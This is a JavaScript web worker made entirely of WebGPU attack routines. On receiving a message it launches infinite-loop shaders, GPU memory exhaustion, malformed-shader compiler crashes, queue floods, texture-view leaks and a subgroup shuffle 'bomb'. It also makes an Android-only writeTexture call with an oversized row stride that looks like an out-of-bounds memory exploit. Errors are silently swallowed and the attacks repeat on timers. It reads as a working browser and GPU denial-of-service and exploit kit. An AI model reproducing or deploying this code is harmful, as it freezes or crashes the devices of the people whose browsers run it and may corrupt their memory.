'use strict';

const DEATHRAY_COMPUTE = `
@group(0) @binding(0) var<storage, read_write> data : array<vec4f>;
@compute @workgroup_size(1) fn main() {
    for (var i: u32 = 0u; i < 1u;) {
        data[i + 1u] = data[i];
    }
}
`;

const DEATHRAY_VERTEX = `
@group(0) @binding(0) var<storage, read> data : array<vec4f>;
@vertex fn vs(@builtin(vertex_index) vi: u32) -> @builtin(position) vec4f {
    var p = array<vec2f, 4>(vec2f(-1.0, -1.0), vec2f(1.0, -1.0), vec2f(-1.0, 1.0), vec2f(1.0, 1.0));
    return vec4f(p[vi] + vec2f(data[0].x * 0.0), 0.0, 1.0);
}
@fragment fn fs() -> @location(0) vec4f {
    return vec4f(1.0, 0.0, 0.0, 1.0);
}
`;

const HEAVY_COMPUTE = `
@group(0) @binding(0) var<storage, read_write> data : array<vec4f>;
@compute @workgroup_size(64) fn main(@builtin(global_invocation_id) gid: vec3u) {
    var x: u32 = gid.x;
    for (var i: u32 = 0u; i < 4096u; i = i + 1u) {
        for (var j: u32 = 0u; j < 4096u; j = j + 1u) {
            x = (x * 1664525u + 1013904223u) ^ bitcast<u32>(data[(i + j) % 4u].x);
            data[(i + j) % 4u].x = bitcast<f32>(x);
        }
    }
}
`;

const F16_CODES = [
    'enable f16;\nconst x: f16 = f16(65520i);\nconst y: i32 = i32(x);\n@compute @workgroup_size(1) fn main() { let z = y; }',
    'enable f16;\nconst a: vec2f = vec2f(2147483647i, 2147483647i);\nconst b: vec2<f16> = vec2<f16>(a);\n@compute @workgroup_size(1) fn main() { let z = b; }'
];

const DUAL_SOURCE = `
enable dual_source_blending;
struct FragOut {
    @location(0) @blend_src(0) color : vec4f,
    @location(0) @blend_src(1) blend : vec4f,
}
@vertex fn vs(@builtin(vertex_index) vi: u32) -> @builtin(position) vec4f {
    var p = array<vec2f, 4>(vec2f(-1.0, -1.0), vec2f(1.0, -1.0), vec2f(-1.0, 1.0), vec2f(1.0, 1.0));
    return vec4f(p[vi], 0.0, 1.0);
}
@fragment fn fs() -> FragOut {
    var o : FragOut;
    o.color = vec4f(1.0, 0.0, 0.0, 1.0);
    o.blend = vec4f(0.5, 0.5, 0.5, 0.5);
    return o;
}
`;

const VIEW_LEAK_VERTEX = `
@vertex fn vs(@builtin(vertex_index) vi: u32) -> @builtin(position) vec4f {
    var p = array<vec2f, 4>(vec2f(-1.0, -1.0), vec2f(1.0, -1.0), vec2f(-1.0, 1.0), vec2f(1.0, 1.0));
    return vec4f(p[vi], 0.0, 1.0);
}
@fragment fn fs() -> @location(0) vec4f {
    return vec4f(0.0, 0.0, 0.0, 1.0);
}
`;

async function nagaPanic() {
    let adapter;
    try {
        adapter = await navigator.gpu.requestAdapter();
    } catch (e) {
        return;
    }
    if (!adapter) return;

    const features = adapter.features ? Array.from(adapter.features) : [];
    let device = null;
    if (features.indexOf('shader-f16') !== -1) {
        try {
            device = await adapter.requestDevice({ requiredFeatures: ['shader-f16'] });
        } catch (e) {}
    }
    if (!device) {
        try {
            device = await adapter.requestDevice();
        } catch (e) {
            return;
        }
    }

    device.lost.catch(function () {});
    for (let i = 0; i < F16_CODES.length; i++) {
        try {
            device.createShaderModule({ code: F16_CODES[i] });
        } catch (e) {}
    }
}

async function deathrayDevice() {
    let adapter;
    try {
        adapter = await navigator.gpu.requestAdapter({ powerPreference: 'high-performance' });
    } catch (e) {
        return;
    }
    if (!adapter) return;

    let device;
    try {
        device = await adapter.requestDevice();
    } catch (e) {
        return;
    }

    device.lost.catch(function () {});
    if (device.addEventListener) device.addEventListener('uncapturederror', function () {});

    try {
        const buffer = device.createBuffer({
            size: 64,
            usage: GPUBufferUsage.STORAGE | GPUBufferUsage.COPY_DST
        });

        let computePipe = null;
        try {
            const mod = device.createShaderModule({ code: DEATHRAY_COMPUTE });
            computePipe = await device.createComputePipelineAsync({
                layout: 'auto',
                compute: { module: mod, entryPoint: 'main' }
            });
        } catch (e) {}

        let heavyPipe = null;
        try {
            const mod = device.createShaderModule({ code: HEAVY_COMPUTE });
            heavyPipe = await device.createComputePipelineAsync({
                layout: 'auto',
                compute: { module: mod, entryPoint: 'main' }
            });
        } catch (e) {}

        let renderPipe = null;
        try {
            const mod = device.createShaderModule({ code: DEATHRAY_VERTEX });
            renderPipe = device.createRenderPipeline({
                layout: 'auto',
                vertex: { module: mod, entryPoint: 'vs' },
                fragment: {
                    module: mod,
                    entryPoint: 'fs',
                    targets: [{ format: 'rgba8unorm' }]
                },
                primitive: { topology: 'triangle-strip' }
            });
        } catch (e) {}

        let cbg = null;
        if (computePipe) {
            try {
                cbg = device.createBindGroup({
                    layout: computePipe.getBindGroupLayout(0),
                    entries: [{ binding: 0, resource: { buffer: buffer } }]
                });
            } catch (e) {}
        }

        let hbg = null;
        if (heavyPipe) {
            try {
                hbg = device.createBindGroup({
                    layout: heavyPipe.getBindGroupLayout(0),
                    entries: [{ binding: 0, resource: { buffer: buffer } }]
                });
            } catch (e) {}
        }

        let rbg = null;
        if (renderPipe) {
            try {
                rbg = device.createBindGroup({
                    layout: renderPipe.getBindGroupLayout(0),
                    entries: [{ binding: 0, resource: { buffer: buffer } }]
                });
            } catch (e) {}
        }

        if (computePipe && cbg) {
            for (let q = 0; q < 128; q++) {
                try {
                    const enc = device.createCommandEncoder();
                    const pass = enc.beginComputePass();
                    pass.setPipeline(computePipe);
                    pass.setBindGroup(0, cbg);
                    pass.dispatchWorkgroups(64);
                    pass.end();
                    device.queue.submit([enc.finish()]);
                } catch (e) {}
            }
        }

        if (heavyPipe && hbg) {
            for (let q = 0; q < 16; q++) {
                try {
                    const enc = device.createCommandEncoder();
                    const pass = enc.beginComputePass();
                    pass.setPipeline(heavyPipe);
                    pass.setBindGroup(0, hbg);
                    pass.dispatchWorkgroups(256);
                    pass.end();
                    device.queue.submit([enc.finish()]);
                } catch (e) {}
            }
        }

        if (renderPipe && rbg) {
            try {
                const tex = device.createTexture({
                    size: [64, 64, 1],
                    format: 'rgba8unorm',
                    usage: GPUTextureUsage.RENDER_ATTACHMENT
                });
                const enc = device.createCommandEncoder();
                const pass = enc.beginRenderPass({
                    colorAttachments: [{
                        view: tex.createView(),
                        loadOp: 'clear',
                        storeOp: 'store',
                        clearValue: { r: 0, g: 0, b: 0, a: 1 }
                    }]
                });
                pass.setPipeline(renderPipe);
                pass.setBindGroup(0, rbg);
                pass.draw(4);
                pass.end();
                device.queue.submit([enc.finish()]);
            } catch (e) {}
        }
    } catch (e) {}
}

async function gpuMemoryHog() {
    let adapter;
    try {
        adapter = await navigator.gpu.requestAdapter();
    } catch (e) {
        return;
    }
    if (!adapter) return;

    let device;
    try {
        device = await adapter.requestDevice();
    } catch (e) {
        return;
    }

    device.lost.catch(function () {});
    const keep = [];
    const maxSize = Math.min((device.limits && device.limits.maxBufferSize) || 268435456, 1024 * 1024 * 1024);

    for (let i = 0; i < 512; i++) {
        if (device.lost) break;
        try {
            keep.push(device.createBuffer({
                size: maxSize,
                usage: GPUBufferUsage.STORAGE | GPUBufferUsage.COPY_DST
            }));
        } catch (e) {}
        if ((i & 7) === 0) await new Promise(function (r) { setTimeout(r, 0); });
    }

    for (let i = 0; i < 128; i++) {
        if (device.lost) break;
        try {
            keep.push(device.createTexture({
                size: [4096, 4096, 1],
                format: 'rgba8unorm',
                usage: GPUTextureUsage.TEXTURE_BINDING | GPUTextureUsage.COPY_DST | GPUTextureUsage.RENDER_ATTACHMENT
            }));
        } catch (e) {}
        if ((i & 3) === 0) await new Promise(function (r) { setTimeout(r, 0); });
    }

    self._gpuKeep = (self._gpuKeep || []).concat(keep);
}

async function dualSourceHang() {
    let adapter;
    try {
        adapter = await navigator.gpu.requestAdapter({ powerPreference: 'high-performance' });
    } catch (e) {
        return;
    }
    if (!adapter || !adapter.features || !adapter.features.has('dual-source-blending')) return;

    let device;
    try {
        device = await adapter.requestDevice({ requiredFeatures: ['dual-source-blending'] });
    } catch (e) {
        return;
    }

    device.lost.catch(function () {});
    if (device.addEventListener) device.addEventListener('uncapturederror', function () {});

    let pipe;
    try {
        const mod = device.createShaderModule({ code: DUAL_SOURCE });
        pipe = device.createRenderPipeline({
            layout: 'auto',
            vertex: { module: mod, entryPoint: 'vs' },
            fragment: {
                module: mod,
                entryPoint: 'fs',
                targets: [{
                    format: 'rgba8unorm',
                    blend: {
                        color: { srcFactor: 'src1', dstFactor: 'one-minus-src1-alpha', operation: 'add' },
                        alpha: { srcFactor: 'one', dstFactor: 'one-minus-src1-alpha', operation: 'add' }
                    }
                }]
            },
            primitive: { topology: 'triangle-strip' }
        });
    } catch (e) {
        return;
    }

    try {
        const tex = device.createTexture({
            size: [64, 64, 1],
            format: 'rgba8unorm',
            usage: GPUTextureUsage.RENDER_ATTACHMENT
        });
        const view = tex.createView();
        self._dualKeep = self._dualKeep || [];
        self._dualKeep.push(tex, view);

        for (let q = 0; q < 256; q++) {
            const enc = device.createCommandEncoder();
            const pass = enc.beginRenderPass({
                colorAttachments: [{
                    view: view,
                    loadOp: 'clear',
                    storeOp: 'store',
                    clearValue: { r: 0, g: 0, b: 0, a: 1 }
                }]
            });
            pass.setPipeline(pipe);
            pass.draw(4);
            pass.end();
            device.queue.submit([enc.finish()]);
        }
    } catch (e) {}
}

async function textureViewLeak() {
    let adapter;
    try {
        adapter = await navigator.gpu.requestAdapter({ powerPreference: 'high-performance' });
    } catch (e) {
        return;
    }
    if (!adapter) return;

    let device;
    try {
        device = await adapter.requestDevice();
    } catch (e) {
        return;
    }

    device.lost.catch(function () {});
    if (device.addEventListener) device.addEventListener('uncapturederror', function () {});

    let pipe;
    try {
        const mod = device.createShaderModule({ code: VIEW_LEAK_VERTEX });
        pipe = device.createRenderPipeline({
            layout: 'auto',
            vertex: { module: mod, entryPoint: 'vs' },
            fragment: {
                module: mod,
                entryPoint: 'fs',
                targets: [{ format: 'rgba8unorm' }]
            },
            primitive: { topology: 'triangle-strip' }
        });
    } catch (e) {
        return;
    }

    const tex = device.createTexture({
        size: [4, 4, 1],
        format: 'rgba8unorm',
        usage: GPUTextureUsage.RENDER_ATTACHMENT | GPUTextureUsage.TEXTURE_BINDING
    });
    const views = [];
    for (let i = 0; i < 32; i++) {
        try { views.push(tex.createView()); } catch (e) {}
    }
    if (!views.length) return;

    self._viewLeakKeep = [device, tex].concat(views);
    const batch = function () {
        for (let s = 0; s < 4; s++) {
            try {
                const enc = device.createCommandEncoder();
                for (let i = 0; i < views.length; i++) {
                    const pass = enc.beginRenderPass({
                        colorAttachments: [{
                            view: views[i],
                            loadOp: 'clear',
                            storeOp: 'store',
                            clearValue: { r: 0, g: 0, b: 0, a: 1 }
                        }]
                    });
                    pass.setPipeline(pipe);
                    pass.draw(4);
                    pass.end();
                }
                device.queue.submit([enc.finish()]);
            } catch (e) {}
        }
        setTimeout(batch, 0);
    };
    batch();
}

const SUBGROUP_SHADER = `
enable subgroups;
@group(0) @binding(0) var<storage, read_write> data : array<u32>;
@compute @workgroup_size(64) fn main(@builtin(global_invocation_id) gid: vec3u) {
    let base = data[gid.x % 1024u];
    let a = subgroupShuffle(base, 127u);
    let b = subgroupShuffleXor(base, 127u);
    let c = subgroupShuffleUp(base, 127u);
    let d = subgroupShuffleDown(base, 127u);
    data[(gid.x + 1u) % 1024u] = a ^ b ^ c ^ d;
}
`;

async function subgroupShuffleBomb() {
    let adapter;
    try {
        adapter = await navigator.gpu.requestAdapter({ powerPreference: 'high-performance' });
    } catch (e) {
        return;
    }
    if (!adapter || !adapter.features || !adapter.features.has('subgroups')) return;

    let device;
    try {
        device = await adapter.requestDevice({ requiredFeatures: ['subgroups'] });
    } catch (e) {
        return;
    }

    device.lost.catch(function () {});
    if (device.addEventListener) device.addEventListener('uncapturederror', function () {});

    let pipe;
    let buf;
    try {
        buf = device.createBuffer({
            size: 4096,
            usage: GPUBufferUsage.STORAGE | GPUBufferUsage.COPY_DST
        });
        const mod = device.createShaderModule({ code: SUBGROUP_SHADER });
        pipe = await device.createComputePipelineAsync({
            layout: 'auto',
            compute: { module: mod, entryPoint: 'main' }
        });
    } catch (e) {
        return;
    }

    let bg;
    try {
        bg = device.createBindGroup({
            layout: pipe.getBindGroupLayout(0),
            entries: [{ binding: 0, resource: { buffer: buf } }]
        });
    } catch (e) {
        return;
    }

    self._subgroupKeep = [device, buf, pipe, bg];
    const blast = function () {
        for (let i = 0; i < 64; i++) {
            try {
                const enc = device.createCommandEncoder();
                const pass = enc.beginComputePass();
                pass.setPipeline(pipe);
                pass.setBindGroup(0, bg);
                pass.dispatchWorkgroups(1024);
                pass.end();
                device.queue.submit([enc.finish()]);
            } catch (e) {}
        }
    };
    blast();
    setInterval(blast, 50);
}

function stressShaderCodes() {
    const codes = [];
    let deep = '0u';
    for (let i = 0; i < 1024; i++) deep = '(' + deep + '+1u)';
    codes.push('@compute @workgroup_size(1) fn main(){ let x:u32=' + deep + '; }');

    const vals = [];
    for (let i = 0; i < 2048; i++) vals.push(i + 'u');
    codes.push('const a = array<u32,2048>(' + vals.join(',') + ');@compute @workgroup_size(1) fn main(){let x=a[2047];}');

    let body = 'var x:u32=g.x;';
    for (let i = 0; i < 512; i++) body += 'x=(x*1664525u+1013904223u)^' + i + 'u;';
    for (let k = 0; k < 24; k++) {
        codes.push('@compute @workgroup_size(64) fn main(@builtin(global_invocation_id) g:vec3u){' + body + '}');
    }

    codes.push('enable f16;@compute @workgroup_size(1) fn main(){let a:vec4<f16>=vec4<f16>(65504.0);let b:vec4<f32>=vec4<f32>(a);}');
    codes.push('@compute @workgroup_size(256) fn main(){var a:array<vec4<f32>,1024>;for(var i=0;i<1024;i++){a[i]=vec4<f32>(f32(i));}}');
    return codes;
}

async function compilerStress() {
    let adapter;
    try {
        adapter = await navigator.gpu.requestAdapter();
    } catch (e) {
        return;
    }
    if (!adapter) return;

    let device;
    try {
        device = await adapter.requestDevice();
    } catch (e) {
        return;
    }

    device.lost.catch(function () {});
    if (device.addEventListener) device.addEventListener('uncapturederror', function () {});
    self._stressKeep = [device];

    const codes = stressShaderCodes();
    for (let i = 0; i < codes.length; i++) {
        try {
            const mod = device.createShaderModule({ code: codes[i] });
            self._stressKeep.push(mod);
            const p = device.createComputePipelineAsync({
                layout: 'auto',
                compute: { module: mod, entryPoint: 'main' }
            });
            if (p && p.catch) p.catch(function () {});
        } catch (e) {}
    }
}

async function queueFlood() {
    let adapter;
    try {
        adapter = await navigator.gpu.requestAdapter();
    } catch (e) {
        return;
    }
    if (!adapter) return;

    let device;
    try {
        device = await adapter.requestDevice();
    } catch (e) {
        return;
    }

    device.lost.catch(function () {});
    if (device.addEventListener) device.addEventListener('uncapturederror', function () {});

    let pipe;
    let bg;
    try {
        const buf = device.createBuffer({ size: 16, usage: GPUBufferUsage.STORAGE | GPUBufferUsage.COPY_DST });
        const mod = device.createShaderModule({
            code: '@group(0) @binding(0) var<storage, read_write> b:array<u32>;@compute @workgroup_size(1) fn main(){b[0]=1u;}'
        });
        pipe = await device.createComputePipelineAsync({
            layout: 'auto',
            compute: { module: mod, entryPoint: 'main' }
        });
        bg = device.createBindGroup({
            layout: pipe.getBindGroupLayout(0),
            entries: [{ binding: 0, resource: { buffer: buf } }]
        });
        self._queueKeep = [device, buf, pipe, bg];
    } catch (e) {
        return;
    }

    for (let i = 0; i < 4096; i++) {
        try {
            const enc = device.createCommandEncoder();
            const pass = enc.beginComputePass();
            pass.setPipeline(pipe);
            pass.setBindGroup(0, bg);
            pass.dispatchWorkgroups(1);
            pass.end();
            device.queue.submit([enc.finish()]);
        } catch (e) {}
    }
    setInterval(function () {
        for (let i = 0; i < 256; i++) {
            try {
                const enc = device.createCommandEncoder();
                const pass = enc.beginComputePass();
                pass.setPipeline(pipe);
                pass.setBindGroup(0, bg);
                pass.dispatchWorkgroups(1);
                pass.end();
                device.queue.submit([enc.finish()]);
            } catch (e) {}
        }
    }, 250);
}

async function dawnWriteTextureOOB() {
    if (!/Android/i.test(navigator.userAgent || '')) return;

    let adapter;
    try {
        adapter = await navigator.gpu.requestAdapter({ featureLevel: 'compatibility' });
    } catch (e) {
        try { adapter = await navigator.gpu.requestAdapter(); } catch (e2) { return; }
    }
    if (!adapter) return;

    let device;
    try {
        device = await adapter.requestDevice();
    } catch (e) {
        return;
    }

    device.lost.catch(function () {});
    if (device.addEventListener) device.addEventListener('uncapturederror', function () {});

    try {
        const tex = device.createTexture({
            size: [256, 2, 1],
            format: 'rgba32uint',
            usage: GPUTextureUsage.COPY_DST | GPUTextureUsage.COPY_SRC
        });
        const data = new Uint8Array(0x1ffff000 + 4096);
        data.fill(0x41);
        self._oobKeep = [device, tex, data];
        device.queue.writeTexture(
            { texture: tex },
            data,
            { offset: 0, bytesPerRow: 0x1ffff000, rowsPerImage: 2 },
            { width: 256, height: 2, depthOrArrayLayers: 1 }
        );
    } catch (e) {}
}

self.onmessage = function (event) {
    if (event.data === 'classic') {
        if (!navigator.gpu) return;
        try { nagaPanic(); } catch (e) {}
        for (let d = 0; d < 8; d++) deathrayDevice();
        setInterval(function () {
            for (let d = 0; d < 2; d++) deathrayDevice();
        }, 1000);
        return;
    }
    if (event.data !== 'go') return;
    if (!navigator.gpu) return;

    setTimeout(function () { dawnWriteTextureOOB(); }, 5000);

    try { nagaPanic(); } catch (e) {}

    for (let d = 0; d < 8; d++) {
        deathrayDevice();
    }

    for (let i = 0; i < 3; i++) {
        gpuMemoryHog();
    }

    for (let i = 0; i < 2; i++) {
        dualSourceHang();
        textureViewLeak();
    }

    setTimeout(function () {
        subgroupShuffleBomb();
        compilerStress();
        queueFlood();
    }, 3000);

    setInterval(function () {
        for (let d = 0; d < 2; d++) {
            deathrayDevice();
        }
    }, 1000);
};
